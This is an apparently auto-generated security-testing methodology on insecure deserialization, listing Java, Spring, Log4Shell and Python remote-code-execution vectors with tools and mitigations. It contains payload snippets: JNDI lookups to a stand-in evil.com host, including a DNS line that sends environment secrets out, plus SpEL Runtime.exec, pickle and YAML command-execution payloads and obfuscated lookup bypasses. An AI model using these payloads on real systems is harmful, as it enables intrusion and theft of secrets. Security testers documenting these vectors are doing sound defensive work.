# Methodology — Insecure Deserialization

> Derived from 5 verified items. Regenerate with `python -m wks.methodgen --class deser --apply`. Do not hand-edit: this file is a projection of the evidence, and edits are lost on the next cycle.

**Surface.** Data is reconstructed into a live object graph whose type system then invokes attacker-reachable behaviour.

**References.** CWE-502 · A08:2021

## Preconditions

_No verified prerequisite items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Reconnaissance signals

_No verified signal items yet._ Derived from evidence only, so this section is empty rather than plausible.


## 1. Test sequence

_Concrete mutations to try. Each is written to be executable, not to be a description of the vulnerability._

**Java RCE: deserialization gadget chains, JNDI/LDAP, SpEL, Groovy, JSP/Servlet, Log4j, Spring, Hibernate, Jackson, Fastjson**

Java RCE vectors: (1) Deserialization: ObjectInputStream.readObject() with gadget chains (CommonsCollections, Spring, Groovy, Jackson, Hibernate, JRE8u20, URLDNS); ysoserial payloads; (2) JNDI/LDAP: InitialContext.lookup("ldap://evil.com/exploit") - Log4Shell, Spring, standalone; (3) SpEL: StandardEvaluationContext with T(java.lang.Runtime).getRuntime().exec(); (4) Groovy: GroovyShell.evaluate(), @Grab AST transformation; (5) JSP/Servlet: JSP scriptlets <% Runtime.getRuntime().exec() %>, file upload to .jsp; (6) Jackson: enableDefaultTyping + gadget chains; (7) Fastjson: @type autoType for JNDI/RCE (CVE-2017-18349, CVE-2022-25845); (8) Hessian/Burlap: deserialization via Hessian service. Detection: test deserialization endpoints, test JNDI lookups, test SpEL/Groovy injection, test Fastjson autoType. Tools: ysoserial, marshalsec, gadgetprobe, nuclei Java templates. Mitigation: Disable deserialization of untrusted data, use JEP 290 serialization filter, disable JNDI, restrict SpEL/Groovy, disable Jackson default typing, Fastjson safeMode.

- *Disproof:* Disable untrusted deserialization, JEP 290 filter, disable JNDI, restrict SpEL/Groovy, Jackson safe config, Fastjson safeMode
- *Evidence:* high_confidence — [fastjson-autotype](local://fastjson-autotype); [jackson-default-typing](local://jackson-default-typing); [java-jndi-rce](local://java-jndi-rce)

**Spring Framework RCE: Spring4Shell (CVE-2022-22965), SpEL injection, Data Binding RCE, Cloud Function RCE**

Spring Framework RCE vectors: (1) Spring4Shell (CVE-2022-22965): Data binding on Tomcat + JDK 9+ exposes AccessLogValve, pipeline rewrite enables RCE; (2) SpEL Injection: #{T(java.lang.Runtime).getRuntime().exec('id')} in @Value, @Query, SpEL expressions; (3) Data Binding RCE: @ModelAttribute binds nested objects, PropertyEditorRegistrar for arbitrary class instantiation; (4) Spring Cloud Function (CVE-2022-22963): routing-expression SpEL injection via spring.cloud.function.routing-expression header; (5) SnakeYAML deserialization: spring.cloud.config.server.git.uri with !!javax.script.ScriptEngineManager; (6) Actuator endpoints: /actuator/env (env modification), /actuator/restart (restart with malicious config); (7) RCE via Groovy: @Grab in scripts, AST transformation. Detection: test SpEL in all inputs, test Data Binding with malicious nested objects, test Cloud Function header, test Actuator endpoints. Tools: nuclei Spring templates, custom SpEL payloads. Mitigation: Upgrade Spring, disable SpEL in user input, restrict Data Binding (allowedFields), secure Actuator endpoints, disable SnakeYAML unsafe loading.

- *Disproof:* Upgrade Spring, disable SpEL in user input, restrict Data Binding, secure Actuator, disable unsafe SnakeYAML
- *Evidence:* high_confidence — [cve-2022-22963](local://cve-2022-22963); [cve-2022-22965](local://cve-2022-22965); [snakeyaml-deserialization](local://snakeyaml-deserialization)

**Insecure deserialization: untrusted data deserialized without validation leading to RCE (Java, .NET, PHP, Python, Node.js)**

Insecure deserialization allows RCE when untrusted data is deserialized without validation. Attack vectors by platform: (1) Java: ObjectInputStream.readObject(), gadget chains (CommonsCollections, Spring, Groovy, Jackson); ysoserial payloads; (2) .NET: BinaryFormatter, ObjectStateFormatter, LosFormatter, JSON.NET TypeNameHandling=Auto; ysoserial.net payloads; (3) PHP: unserialize(), Phar deserialization, __wakeup, __destruct, __toString magic methods; (4) Python: pickle.loads(), yaml.load() (unsafe), marshal; (5) Node.js: node-serialize, funcster, eval in serialized objects; (6) Ruby: Marshal.load, YAML.load. Detection: test serialized object injection, gadget chain probing, magic method triggers. Tools: ysoserial, ysoserial.net, gadgetprobe, PHPGGC, custom deserialization testers. Mitigation: Avoid deserializing untrusted data, use safe formats (JSON without type info), integrity checks (signing), allowlist classes, disable dangerous gadgets.

- *Disproof:* Avoid deserializing untrusted data, use safe formats (JSON), integrity checks, allowlist classes, disable dangerous gadgets
- *Evidence:* high_confidence — [cwe-502](local://cwe-502); [owasp-deserialization](local://owasp-deserialization); [phpggc-tool](local://phpggc-tool)

**Log4Shell (CVE-2021-44228): JNDI injection via log4j2 lookup pattern ${jndi:ldap://evil.com/a} for RCE**

Log4Shell (CVE-2021-44228) is a critical RCE in Apache Log4j2 via JNDI lookup. Attack vectors: (1) Basic JNDI: ${jndi:ldap://evil.com/exploit}; (2) Lowercase bypass: ${jndi:ldap://evil.com}; (3) Nested lookups: ${${::-j}${::-n}${::-d}${::-i}:...}; (4) Environment variable: ${jndi:ldap://${env:SERVER}.evil.com}; (5) DNS exfiltration: ${jndi:dns://${env:SECRET}.evil.com}; (6) HTTP headers: User-Agent, X-Forwarded-For, Referer, X-Api-Version; (7) Log4j2 configuration: log4j2.formatMsgNoLookups=true mitigation bypass. Affected versions: 2.0-beta9 to 2.14.1. Detection: test JNDI payloads in all input fields, headers, logs; DNS callback monitoring. Tools: log4j-scan, nuclei log4j templates, custom JNDI payloads. Mitigation: Upgrade to 2.17.0+, set log4j2.formatMsgNoLookups=true, remove JndiLookup class, WAF rules.

- *Disproof:* Upgrade to 2.17.0+, log4j2.formatMsgNoLookups=true, remove JndiLookup class, WAF rules
- *Evidence:* high_confidence — [cve-2021-44228](local://cve-2021-44228); [jndi-exploit-kit](local://jndi-exploit-kit); [log4j-mitigation](local://log4j-mitigation)

**Python RCE: pickle/yaml deserialization, eval/exec, subprocess, template injection, flask/django debug RCE, __reduce__ gadget chains**

Python RCE vectors: (1) pickle.loads(): __reduce__ returns (exec, ('id',)) for RCE; (2) yaml.load() unsafe: !!python/object/apply:subprocess.check_output ['id']; (3) eval()/exec(): eval(user_input), exec(user_input); (4) subprocess: subprocess.run(user_input, shell=True); (5) Template injection: Jinja2, Mako, Django templates with user input; (6) Flask debug: /console with PIN bypass, debugger PIN brute force; (7) Django debug: DEBUG=True exposes traceback with interactive console; (8) marshal.loads(): code object deserialization. Detection: test pickle/yaml deserialization, test eval/exec sinks, test template injection, test debug endpoints. Tools: Python deserialization payloads (PHPGGC style), custom pickle/yaml testers. Mitigation: Never deserialize untrusted data (use JSON), avoid eval/exec, no shell=True, disable debug in production, sandbox templates, use safe_load for YAML.

- *Disproof:* Never deserialize untrusted data, avoid eval/exec, no shell=True, disable debug, sandbox templates, safe_load
- *Evidence:* high_confidence — [django-debug-rce](local://django-debug-rce); [flask-debug-rce](local://flask-debug-rce); [python-marshal-rce](local://python-marshal-rce)

## Validation

_No verified validation items yet._ Derived from evidence only, so this section is empty rather than plausible.


## False-positive rejection

_No verified fp_rule items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Known bypasses

_No verified bypass items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Chaining

_No verified chain_link items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Impact

_No verified impact items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Coverage gap

These stages have no verified evidence and are therefore absent above: Preconditions, Reconnaissance signals, Validation, False-positive rejection, Known bypasses, Chaining, Impact.
A procedure with a missing validation stage is not safe to act on — it produces findings rather than proofs.

---

*Generated from the evidence base. Where this file and the database disagree, the database is correct.*
